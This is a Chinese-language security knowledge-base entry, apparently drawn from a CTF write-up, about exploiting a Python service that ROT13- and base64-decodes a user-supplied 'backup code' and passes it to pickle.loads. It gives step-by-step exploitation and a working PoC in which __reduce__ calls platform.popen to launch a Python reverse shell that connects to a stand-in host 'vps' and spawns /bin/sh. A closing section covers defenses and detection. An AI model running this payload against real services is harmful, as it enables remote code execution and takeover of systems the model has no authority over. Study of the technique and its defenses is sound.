---
id: web-python-deserialization-backup-code-rot13-base64-pickle-loads-reduce-platform-popen
title: Python 服务备份码先 ROT13 再 base64 解码后 pickle.loads：__reduce__ 返回 platform.popen 反弹 shell
type: scenario
domain: web
path: web/python/deserialization
technique: backup-code-rot13-base64-pickle-loads-reduce-platform-popen
tags:
- python
- pickle
- deserialization
- rot13
- base64
- reduce
- platform-popen
- reverse-shell
- service
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1350
  verified_at: '2026-12-17T07:20:33+08:00'
  notes: 已对照原文与4张截图核对：菜单备份/加载备份、直接 base64 解码报 invalid load key \xb4、ROT13+base64 解码顺序 pickle.loads(base64.b64decode(codecs.encode(s,"rot-13")))、__reduce__ 返回 platform.popen 执行 python -c 反弹 shell（nc 监听收到 /bin/sh 并 ls/cat flag）均与原文一致；原文未写受影响版本，未设；无 CVE；无比赛名/题目名/flag 值。
url: /docs/web/python/deserialization/web-python-deserialization-backup-code-rot13-base64-pickle-loads-reduce-platform-popen/
draft: false
kb_aliases:
- pickle 备份码反序列化
- ROT13 base64 pickle
- 恢复备份功能 pickle.loads
- __reduce__ platform.popen
- pickle 反弹 shell
- 网络服务 pickle 反序列化
---

## 一句话结论

Python 写的网络服务把“备份清单”导出成一串编码文本、在“从备份恢复”时原样还原并 `pickle.loads`：直接 base64 解码会报 `invalid load key, '\xb4'`，说明编码顺序是先 `pickle.dumps` → base64 → 再套一层 ROT13，解码时需 `pickle.loads(base64.b64decode(codecs.encode(s, "rot-13")))`；构造带 `__reduce__`（返回 `(platform.popen, ("python -c '...'",))`）的对象做同样编码后输入即可在服务进程内执行命令、反弹 shell。

## 原理

- **入口识别**：服务通过 nc 提供菜单（添加条目 / 打印清单 / 备份 / 加载备份）。备份返回一串类似 base64 的字符串，加载备份时把它还原成对象——文本里出现 “Pickle” 字样（例如条目名里带 Pickle）是 Python pickle 序列化的提示。
- **编码顺序倒推**：把备份串直接 `pickle.loads(base64.b64decode(s))` 会得到 `_pickle.UnpicklingError: invalid load key, '\xb4'`，因为 base64 解码出来的不是合法 opcode；与正常序列化串对比发现中间还多了一层 ROT13：解码端是 `pickle.loads(base64.b64decode(codecs.encode(s, "rot-13")))`，即服务端先对整串做 ROT13 再 base64 解码。
- **pickle 即代码执行**：`pickle.loads` 遇到类的 `__reduce__` 方法会按其返回的 `(callable, args)` 调用 `callable(*args)`。示例用 `platform.popen(cmd)` 执行 `python -c 'import socket,subprocess,os; s=socket.socket(); s.connect((vps, port)); os.dup2(s.fileno(),0/1/2); p=subprocess.call(["/bin/sh","-i"])'` 反弹交互 shell。
- **编码客户端**：与服务端对称，`pickle.dumps(Exploit())` → `base64.b64encode` → `str` → `codecs.encode(..., "rot-13")` 得到最终载荷；ROT13 是最外层，所以解码时最先还原。
- **无白名单**：服务端直接 `pickle.loads` 任意类，不做 `find_class` 限制；`platform.popen` 只是演示用的 sink，`os.system`、`subprocess.*`、`builtins.eval` 等同理。

## 触发条件

- 服务端把客户端可控的编码串（备份码、导入数据、恢复清单等）经 base64（和/或 ROT13 等简单替换编码）解码后直接 `pickle.loads`，无签名、无 `RestrictedUnpickler` 白名单。
- 能连到服务并调用对应的恢复/导入功能（示例为 nc 菜单的“加载备份”项）。
- 目标进程权限足够执行命令，且目标可反向连接攻击机（或可改用回显/带外外传方式）。

## 利用步骤

1. 连接服务，用“备份”功能拿一条样本串，尝试 `pickle.loads(base64.b64decode(s))`，报 `invalid load key` 即考虑还有一层编码（ROT13/hex 等）。
2. 用 `pickle.loads(base64.b64decode(codecs.encode(s, "rot-13")))` 还原正常对象确认编码顺序。
3. 写 `Exploit` 类实现 `__reduce__`，返回 `(platform.popen, ("python -c '...reverse shell...'",))`。
4. 对 `pickle.dumps(Exploit())` 做 base64、再 `codecs.encode(..., "rot-13")`，得到载荷串。
5. 在 VPS 监听端口，把载荷输入“加载备份”处，收到反弹 shell。

## PoC

```python
import base64, pickle, codecs, platform

class Exploit(object):
    def __reduce__(self):
        return (platform.popen, (
            "python -c 'import socket,subprocess,os;"
            "s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);"
            "s.connect((\"vps\",20004));"
            "os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);"
            "p=subprocess.call([\"/bin/sh\",\"-i\"]);'",))

exp = codecs.encode(str(base64.b64encode(pickle.dumps(Exploit()))), "rot-13")
print(exp)
```

服务端解码逻辑（与上面编码对称）：

```python
# s 来自“加载备份”的输入
pickle.loads(base64.b64decode(codecs.encode(s, "rot-13")))
```

```text
# 备份载荷直接 base64 解码时的报错（说明编码顺序不是单纯的 base64）
_pickle.UnpicklingError: invalid load key, '\xb4'.
```

## 变体与关联

- **Cookie base64 + pickle.loads（Web 入口）**：[[web-python-deserialization-cookie-base64-pickle-loads-rce]]。
- **长度受限时的最短载荷**：[[web-python-deserialization-pickle-minimal-payload-under-length-limit]]。
- **黑名单/白名单绕过**：`__reduce__` 被过滤时可改用 [[web-python-deserialization-pickle-blacklist-eval-pty-spawn]]、[[web-python-deserialization-pickle-blacklist-miss-subprocess-run-opcode]]。
- **ROT13/编码变换仅为混淆**：pickle 的 opcode 是明文（`c` GLOBAL、`R` REDUCE 等），ROT13 与 base64 只是让安全设备/人眼不直接看到特征串，不构成防护。
- **反弹 shell 一行式选型**：[[pentest-c2-linux-reverse-shell-oneliner-interpreter-selection]]。

## 检测与防御

- 不要对不可信输入用 pickle；改成 JSON 等纯数据格式，或使用 `RestrictedUnpickler` 严格白名单并在反序列化前用 `pickletools.genops` 拒绝 GLOBAL/REDUCE。
- 对“备份码”等客户端返回值加 HMAC 签名，编码（base64/ROT13）不提供完整性与安全性。
- 检测：解码后的载荷出现 `c` 开头的 GLOBAL opcode（如 `platform\npopen`、`posix\nsystem`、`subprocess\nPopen`）；服务进程派生 `sh`/`python` 子进程或出现异常出站连接。
